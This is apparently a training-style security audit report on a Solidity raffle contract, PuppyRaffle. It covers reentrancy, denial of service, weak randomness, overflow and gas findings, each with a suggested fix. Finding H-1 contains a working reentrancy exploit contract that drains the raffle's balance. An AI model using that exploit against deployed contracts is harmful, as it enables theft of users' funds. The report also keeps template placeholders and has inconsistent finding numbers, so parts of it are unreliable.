---
title: Protocol Audit Report
author: Cyfrin.io
date: Oct 5, 2025
header-includes:
  - \usepackage{titling}
  - \usepackage{graphicx}
---

\begin{titlepage}
    \centering
    \begin{figure}[h]
        \centering
        \includegraphics[width=0.5\textwidth]{report-image.png} 
    \end{figure}
    \vspace*{2cm}
    {\Huge\bfseries Protocol Audit Report\par}
    \vspace{1cm}
    {\Large Version 1.0\par}
    \vspace{2cm}
    {\Large\itshape Cyfrin.io\par}
    \vfill
    {\large \today\par}
\end{titlepage}

\maketitle

<!-- Your report starts here! -->

Prepared by: [Cyfrin]
Lead Auditors: 
- Mahima Chauhan

# Table of Contents
- [Table of Contents](#table-of-contents)
- [Protocol Summary](#protocol-summary)
- [Disclaimer](#disclaimer)
- [Risk Classification](#risk-classification)
- [Audit Details](#audit-details)
  - [Scope](#scope)
- [PuppyRaffle Audit Findings](#puppyraffle-audit-findings)
  - [High Risk Findings](#high-risk-findings)
    - [\[H-1\] Reentrancy attack in `PuppyRaffle::refund` allows entrant to drain raffle balance](#h-1-reentrancy-attack-in-puppyrafflerefund-allows-entrant-to-drain-raffle-balance)
  - [Medium Risk Findings](#medium-risk-findings)
    - [\[M-1\] Denial of Service (DoS) in `PuppyRaffle::enterRaffle` due to duplicate checking unbounded loop](#m-1-denial-of-service-dos-in-puppyraffleenterraffle-due-to-duplicate-checking-unbounded-loop)
  - [Gas Optimization Findings](#gas-optimization-findings)
    - [\[G-1\] Unchanged state variables should be declared constant or immutable](#g-1-unchanged-state-variables-should-be-declared-constant-or-immutable)
    - [\[G-2\] Storage variables in a loop should be cached](#g-2-storage-variables-in-a-loop-should-be-cached)
  - [Informational/Low Risk Findings](#informationallow-risk-findings)
    - [\[L-1\] Using an outdated version of Solidity is not recommended](#l-1-using-an-outdated-version-of-solidity-is-not-recommended)
    - [\[L-1\] `PuppyRaffle::getActivePlayerIndex1` returns 0 for non-exestent players and players at index 0 causing players to incrorrectly think they have not entered the raffle](#l-1-puppyrafflegetactiveplayerindex1-returns-0-for-non-exestent-players-and-players-at-index-0-causing-players-to-incrorrectly-think-they-have-not-entered-the-raffle)
    - [\[S-#\] TITLE: Weak randomeness in `PuppyRaffle: : selectWinner` allows users to influence or precdict the winner.](#s--title-weak-randomeness-in-puppyraffle--selectwinner-allows-users-to-influence-or-precdict-the-winner)
    - [\[I-5\] Use of "magic" numbers is discouraged](#i-5-use-of-magic-numbers-is-discouraged)
    - [\[H-3\] Integer overflow of `PuppyRaffle::totalFees` loses fees](#h-3-integer-overflow-of-puppyraffletotalfees-loses-fees)
    - [\[M-4\] Smart Contract wallet raffle winners without a `receive` or a `fallback` will block the start of a new contest](#m-4-smart-contract-wallet-raffle-winners-without-a-receive-or-a-fallback-will-block-the-start-of-a-new-contest)
    - [\[I-6\] State Changes are Missing Events](#i-6-state-changes-are-missing-events)

# Protocol Summary

Protocol does X, Y, Z

# Disclaimer

The YOUR_NAME_HERE team makes all effort to find as many vulnerabilities in the code in the given time period, but holds no responsibilities for the findings provided in this document. A security audit by the team is not an endorsement of the underlying business or product. The audit was time-boxed and the review of the code was solely on the security aspects of the Solidity implementation of the contracts.

# Risk Classification

|            |        | Impact |        |     |
| ---------- | ------ | ------ | ------ | --- |
|            |        | High   | Medium | Low |
|            | High   | H      | H/M    | M   |
| Likelihood | Medium | H/M    | M      | M/L |
|            | Low    | M      | M/L    | L   |

We use the [CodeHawks](https://docs.codehawks.com/hawks-auditors/how-to-evaluate-a-finding-severity) severity matrix to determine severity. See the documentation for more details.

# Audit Details 
## Scope 

Commit Hash: 2a47715b30cf11ca82db148704e67652ad679cd8
In Scope:
./src/
- PuppyRaffle.sol
# PuppyRaffle Audit Findings

## High Risk Findings

### [H-1] Reentrancy attack in `PuppyRaffle::refund` allows entrant to drain raffle balance 

**Description:** The `PuppyRaffle::refund` function does not follow CEI (Checks, Effects, Interactions) pattern and as a result, enables participants to drain the contract balance.
​
In the `PuppyRaffle::refund` function, we first make an external call to the `msg.sender` address and only after making that call do we update the `PuppyRaffle::players` array.
​
```solidity
function refund(uint256 playerIndex) public {
    address playerAddress = players[playerIndex];
    require(playerAddress == msg.sender, "PuppyRaffle: Only the player can refund");
    require(playerAddress != address(0), "PuppyRaffle: Player already refunded, or is not active");

@>  payable(msg.sender).sendValue(entranceFee);  // External call first - VULNERABLE
@>  players[playerIndex] = address(0);           // State change after - TOO LATE

    emit RaffleRefunded(playerAddress);
}
```
**Proof of Concept:** 
1. User enter the raffle 
2. Attacker sets up a contract with a `fallback` function that calls `PuppyRaffle::refund` 
3. Attacker enters the raffle 
4. Attacker calls `PuppyRaffle::refund` from their attack contract, draining the contract balance. 
**Proof of Code:** 
<details>
<summary>Exploit Contract</summary>

```solidity
contract ReentrancyAttacker {
    PuppyRaffle puppyRaffle;
    uint256 entranceFee;
    uint256 attackerIndex;
    constructor(PuppyRaffle _puppyRaffle) {
        puppyRaffle = _puppyRaffle;
        entranceFee = puppyRaffle.entranceFee();
    }
​
    function attack() public payable {
        address[] memory players = new address[](1);
        players[0] = address(this);
        puppyRaffle.enterRaffle{value: entranceFee}(players);
        attackerIndex = puppyRaffle.getActivePlayerIndex(address(this));
        puppyRaffle.refund(attackerIndex);
    }
    function _stealMoney() internal {
        if(address(puppyRaffle).balance >= entranceFee) {
            puppyRaffle.refund(attackerIndex);
        }

    }
    fallback() external payable {
        _stealMoney(); 
    }
    receive() external payable {
        _stealMoney(); 
    }
    
}


```
**Recommended Mitigation:** To prevent this, we should have the `PuppyRaffle::refund` function update the `players` array before making the external call. Additionally we should move the event emission up as well.

```diff
function refund(uint256 playerIndex) public {
    address playerAddress = players[playerIndex];
    require(playerAddress == msg.sender, "PuppyRaffle: Only the player can refund");
    require(playerAddress != address(0), "PuppyRaffle: Player already refunded, or is not active");
+   players[playerIndex] = address(0);
+   emit RaffleRefunded(playerAddress);
    payable(msg.sender).sendValue(entranceFee);
-   players[playerIndex] = address(0);
-   emit RaffleRefunded(playerAddress);
}
```

</details>

## Medium Risk Findings

### [M-1] Denial of Service (DoS) in `PuppyRaffle::enterRaffle` due to duplicate checking unbounded loop

**Description:** The `PuppyRaffle::enterRaffle` function loops through the `players` array to check for duplicates. However, the longer the `PuppyRaffle::players` array is, the more checks a new player will have to make. This means the gas costs for players who enter right when the raffle starts will be dramatically lower than those who enter later. Every additional address in the `players` array is an additional check the loop will have to make.

```solidity
// @audit DoS Attack - O(n²) complexity
@> for(uint256 i = 0; i < players.length - 1; i++){
    for(uint256 j = i + 1; j < players.length; j++){
        require(players[i] != players[j], "PuppyRaffle: Duplicate Player");
    }
}
```

**Impact:** The gas costs for raffle entrants will greatly increase as more players enter the raffle, discouraging later users from entering and causing a rush at the start of a raffle to be one of the first entrants in queue.

An attacker might make the `PuppyRaffle::players` array so big that no one else enters, guaranteeing themselves the win.

**Proof of Concept:**
If we have 2 sets of 100 players enter, the gas costs will be as such:
- 1st 100 players: ~6,650,327 gas
- 2nd 100 players: ~18,068,138 gas

This is more than 2.7x more expensive for the second 100 players.

<details>
<summary>PoC Test Code</summary>

```solidity
function test_denialofservice() public {
    // set a non-zero gas price
    vm.txGasPrice(1 gwei);

    uint256 players = 100; 
    address[] memory allplayers = new address[](players);

    for (uint256 i = 0; i < players; i++) {
        allplayers[i] = address(uint160(i)); 
    }

    // measure gas for first 100 players
    uint256 gasStart = gasleft();
    puppyRaffle.enterRaffle{value: entranceFee * allplayers.length}(allplayers);
    uint256 gasEnd = gasleft();

    uint256 gasUnits = gasStart - gasEnd;
    uint256 gasCost = gasUnits * tx.gasprice;
    console.log("Gas units (first 100):", gasUnits);
    console.log("Gas cost in wei (first 100):", gasCost);

    // second batch of 100 players
    address[] memory allplayerssecond = new address[](players);
    for (uint256 i = 0; i < players; i++) {
        allplayerssecond[i] = address(uint160(i + players)); 
    }

    uint256 gasStartSecond = gasleft();
    puppyRaffle.enterRaffle{value: entranceFee * allplayerssecond.length}(allplayerssecond);
    uint256 gasEndSecond = gasleft();

    uint256 gasUnitsSecond = gasStartSecond - gasEndSecond;
    uint256 gasCostSecond = gasUnitsSecond * tx.gasprice;
    console.log("Gas units (second 100):", gasUnitsSecond);
    console.log("Gas cost in wei (second 100):", gasCostSecond);
    assert(gasCost < gasCostSecond);
}

```

</details>

**Recommended Mitigation:** 
There are several ways to mitigate this issue:

1. **Option 1: Use a mapping to track duplicates**
```diff
+    mapping(address => uint256) public addressToRaffleId;
+    uint256 public raffleId = 0;
    
    function enterRaffle(address[] memory newPlayers) public payable {
        require(msg.value == entranceFee * newPlayers.length, "PuppyRaffle: Must send enough to enter raffle");
        
+       // Check for duplicates only from the new players
+       for (uint256 i = 0; i < newPlayers.length; i++) {
+           require(addressToRaffleId[newPlayers[i]] != raffleId, "PuppyRaffle: Duplicate player");
+       }
        
        for (uint256 i = 0; i < newPlayers.length; i++) {
            players.push(newPlayers[i]);
+           addressToRaffleId[newPlayers[i]] = raffleId;
        }
        
-       // Check for duplicates  
-       for (uint256 i = 0; i < players.length; i++) {
-           for (uint256 j = i + 1; j < players.length; j++) {
-               require(players[i] != players[j], "PuppyRaffle: Duplicate player");
-           }
-       }
        emit RaffleEnter(newPlayers);
    }
    
    function selectWinner() external {
+       raffleId = raffleId + 1;
        require(block.timestamp >= raffleStartTime + raffleDuration, "PuppyRaffle: Raffle not over");

```

## Gas Optimization Findings

### [G-1] Unchanged state variables should be declared constant or immutable 

**Description:** Reading from storage is much more expensive than reading from a constant or immutable variable.

**Instances:**
- `PuppyRaffle::raffleDuration` should be `immutable`
- `PuppyRaffle::commonImageUri` should be `constant`
- `PuppyRaffle::rareImageUri` should be `constant` 
- `PuppyRaffle::legendaryImageUri` should be `constant`

### [G-2] Storage variables in a loop should be cached 

**Description:** Reading from storage in a loop wastes gas on each iteration.

```diff
function enterRaffle(address[] memory newPlayers) public payable {
+   uint256 playersLength = players.length;
-   for (uint256 i = 0; i < players.length - 1; i++) {
+   for (uint256 i = 0; i < playersLength - 1; i++) {
-       for (uint256 j = i + 1; j < players.length; j++) {
+       for (uint256 j = i + 1; j < playersLength; j++) {
            require(players[i] != players[j], "PuppyRaffle: Duplicate player");
        }
    }
}
```


## Informational/Low Risk Findings

### [L-1] Using an outdated version of Solidity is not recommended 
**Description:** `solc` frequently releases new compiler versions. Using an old version prevents access to new Solidity security checks. We also recommend avoiding complex pragma statements. 

**Recommendation** 
Deploy with any of the following Solidity versions: 
`0.8.18` 
The recommendations take into account: 

### [L-1] `PuppyRaffle::getActivePlayerIndex1` returns 0 for non-exestent players and players at index 0 causing players to incrorrectly think they have not entered the raffle

**Description** If a player is in the `PuppyRaffle::players` array index 0, this will return 0, but according to the natspec it will also return 
```js
function getActivePlayerIndex(address player) external view returns (uint256) {
        for (uint256 i = 0; i < players.length; i++) {
            if (players[i] == player) {
                return i;
            }
        }
        return 0;
    }
```
**Impact:** A player at index 0 may incorrectly think they have not entered the raffle and attempt to enter the raffle again, wasting gas.

**Impact:** A player at index 0 may incorrectly think they have not entered the raffle and attempt to enter the raffle again, wasting gas.
**Recommendations:** The easiest recommendation would be to revert if the player is not in the array instead of returning 0.
​
You could also reserve the 0th position for any competition, but an even better solution might be to return an `int256` where the function returns -1 if the player is not active.

**Title:** [I-4] does not follow CEI, which is not a best practice
​
It's best to keep code clean and follow CEI (Checks, Effects, Interactions).
​
    ```diff
-   (bool success,) = winner.call{value: prizePool}("");
-   require(success, "PuppyRaffle: Failed to send prize pool to winner");
        _safeMint(winner, tokenId);
+   (bool success,) = winner.call{value: prizePool}("");
+   require(success, "PuppyRaffle: Failed to send prize pool to winner");
  
+   ```

### [S-#] TITLE: Weak randomeness in `PuppyRaffle: : selectWinner` allows users to influence or precdict the winner. 

 
**Description:** Hashing `msg.sender`, `block,timestamp` and `block.difficulty` together creates a predictable final number. A predictable number is not a good random number. Malicious users can manipulate these values or know them ahead of time to choose the winner of the raffle themselves.
​
**Note:** This additionally means users could front-run this function and call `refund` if they see they are not the winner.

**Proof of Concept:**
​
1. Validators can know the values of `block.timestamp` and `block.difficulty` ahead of time and usee that to predict when/how to participate. See the [solidity blog on prevrandao](https://soliditydeveloper.com/prevrandao). `block.difficulty` was recently replaced with prevrandao.
2. User can mine/manipulate their `msg.sender` value to result in their address being used to generate the winner!
3. Users can revert their `selectWinner` transaction if they don't like the winner or resulting puppy.

**Recommended Mitigation:** Consider using a cryptographically provable random number generator such as [Chainlink VRF](https://docs.chain.link/vrf)

### [I-5] Use of "magic" numbers is discouraged
​
It can be confusing to see number literals in a codebase, and it's much more readable if the numbers are given a name.
​
Examples:
    ```js
    uint256 public constant PRIZE_POOL_PERCENTAGE = 80;
    uint256 public constant FEE_PERCENTAGE = 20;
    uint256 public constant POOL_PRECISION = 100;
​
    uint256 prizePool = (totalAmountCollected * PRIZE_POOL_PERCENTAGE) / POOL_PRECISION;
    uint256 fee = (totalAmountCollected * FEE_PERCENTAGE) / POOL_PRECISION;
    ```

### [H-3] Integer overflow of `PuppyRaffle::totalFees` loses fees

**Description:** In solidity versions prior to `0.8.0` integers were subject to integer overflows.
​
    ```js
    uint64 myVar = type(uint64).max
    // 18446744073709551615
    myVar = myVar + 1
    // myVar will be 0
    ```
​
**Impact:** In `PuppyRaffle::selectWinner`, `totalFees` are accumulated for the `feeAddress` to collect later in `PuppyRaffle::withdrawFees`. However, if the `totalFees` variable overflows, the `feeAddress` may not collect the correct amount of fees, leaving fees permanently stuck in the contract

**Recommended Mitigation:** There are a few recommended mitigations here.
​
1. Use a newer version of Solidity that does not allow integer overflows by default.
    ```diff
    - pragma solidity ^0.7.6;
    + pragma solidity ^0.8.18;
    ```
Alternatively, if you want to use an older version of Solidity, you can use a library like OpenZeppelin's `SafeMath` to prevent integer overflows.
​
1. Use a `uint256` instead of a `uint64` for `totalFees`.
    ```diff
    - uint64 public totalFees = 0;
    + uint256 public totalFees = 0;
    ```
2. Remove the balance check in `PuppyRaffle::withdrawFees`
    ```diff
    - require(address(this).balance == uint256(totalFees), "PuppyRaffle: There are currently players active!");
    ```
We additionally want to bring your attention to another attack vector as a result of this line in a future finding.

### [M-4] Smart Contract wallet raffle winners without a `receive` or a `fallback` will block the start of a new contest
​
**Description:** The `PuppyRaffle::selectWinner` function is responsible for resetting the lottery. However, if the winner is a smart contract wallet that rejects payment, the lottery would not be able to restart.
​
Non-smart contract wallet users could reenter, but it might cost them a lot of gas due to the duplicate check.
​
**Impact:** The `PuppyRaffle::selectWinner` function could revert many times, and make it very difficult to reset the lottery, preventing a new one from starting.
​
Also, true winners would not be able to get paid out, and someone else would win their money!
​
**Proof of Concept:**
1. 10 smart contract wallets enter the lottery without a fallback or receive function.
2. The lottery ends
3. The `selectWinner` function wouldn't work, even though the lottery is over!
​
**Recommended Mitigation:** There are a few options to mitigate this issue.
​
1. Do not allow smart contract wallet entrants (not recommended)
2. Create a mapping of addresses -> payout so winners can pull their funds out themselves, putting the owners on the winner to claim their prize. (Recommended)
   
### [I-6] State Changes are Missing Events
​
A lack of emitted events can often lead to difficulty of external or front-end systems to accurately track changes within a protocol.
​
It is best practice to emit an event whenever an action results in a state change.
​
Examples:
- `PuppyRaffle::totalFees` within the `selectWinner` function
- `PuppyRaffle::raffleStartTime` within the `selectWinner` function
- `PuppyRaffle::totalFees` within the `withdrawFees` function


